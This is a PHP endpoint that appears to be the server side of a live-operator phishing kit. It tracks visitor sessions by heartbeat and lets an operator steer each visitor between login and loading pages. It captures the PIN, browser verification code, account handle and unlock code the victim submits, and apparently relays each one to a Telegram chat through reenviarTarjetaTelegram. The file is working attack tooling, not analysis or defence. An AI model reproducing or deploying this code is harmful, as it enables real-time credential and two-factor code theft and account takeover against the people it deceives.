<?php
require_once __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate');

$action = (string)($_GET['action'] ?? '');
$sid = limpiarId((string)($_GET['sid'] ?? ''));

$inputJson = json_decode((string)file_get_contents('php://input'), true);
if (!is_array($inputJson)) {
    $inputJson = [];
}
if ($sid === '' && !empty($inputJson['sid'])) {
    $sid = limpiarId((string)$inputJson['sid']);
}

if ($sid === '') {
    echo json_encode(['error' => 'Falta sid']);
    exit;
}

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'estado' => 'activo',
        'destino' => 'login',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];

if ($action === 'latido') {
    $estabaDesconectado = !estaEnLinea($s);
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();

    $cambio = false;
    if ($estabaDesconectado || ($s['ultima_conexion_telegram'] ?? null) !== true) {
        $s['ultima_conexion_telegram'] = true;
        reenviarTarjetaTelegram($sid, $s);
        $cambio = true;
    }
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok', 'sid' => $sid, 'reenviado' => $cambio]);
    exit;
}

if ($action === 'desconectar') {
    if (empty($s['desconectado_pendiente_desde'])) {
        $s['desconectado_pendiente_desde'] = time();
    }
    $cambio = sincronizarEstadoConexionTelegram($sid, $s);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'pendiente', 'reenviado' => $cambio]);
    exit;
}

if ($action === 'estado') {
    $enLinea = estaEnLinea($s);
    $cambio = sincronizarEstadoConexionTelegram($sid, $s);
    if ($cambio) {
        guardarSesiones($sesiones);
    }
    echo json_encode([
        'sid' => $sid,
        'estado' => (string)($s['estado'] ?? 'activo'),
        'destino' => (string)($s['destino'] ?? 'carga'),
        'error' => !empty($s['error']),
        'intentos_pass_err' => (int)($s['intentos_pass_err'] ?? 0),
        'en_linea' => $enLinea,
    ]);
    exit;
}

if ($action === 'responder_pin') {
    $pin = trim((string)($inputJson['pin'] ?? ''));
    $s['pin'] = $pin;
    $s['estado'] = 'pin_enviado';
    $s['destino'] = 'carga';
    $s['error'] = false;
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['ultima_conexion_telegram'] = true;
    reenviarTarjetaTelegram($sid, $s);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_navegador') {
    $codigo = trim((string)($inputJson['codigo_navegador'] ?? ''));
    $s['codigo_navegador'] = $codigo;
    $s['estado'] = 'navegador_enviado';
    $s['destino'] = 'carga';
    $s['error'] = false;
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['ultima_conexion_telegram'] = true;
    reenviarTarjetaTelegram($sid, $s);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_arroba') {
    $arroba = trim((string)($inputJson['arroba'] ?? ''));
    $s['arroba'] = $arroba;
    $s['estado'] = 'arroba_enviado';
    $s['destino'] = 'carga';
    $s['error'] = false;
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['ultima_conexion_telegram'] = true;
    reenviarTarjetaTelegram($sid, $s);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_desbloquear') {
    $codigo = trim((string)($inputJson['codigo_desbloqueo'] ?? ''));
    $s['codigo_desbloqueo'] = $codigo;
    $s['estado'] = 'desbloquear_enviado';
    $s['destino'] = 'carga';
    $s['error'] = false;
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['ultima_conexion_telegram'] = true;
    reenviarTarjetaTelegram($sid, $s);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

echo json_encode(['error' => 'Accion no valida']);
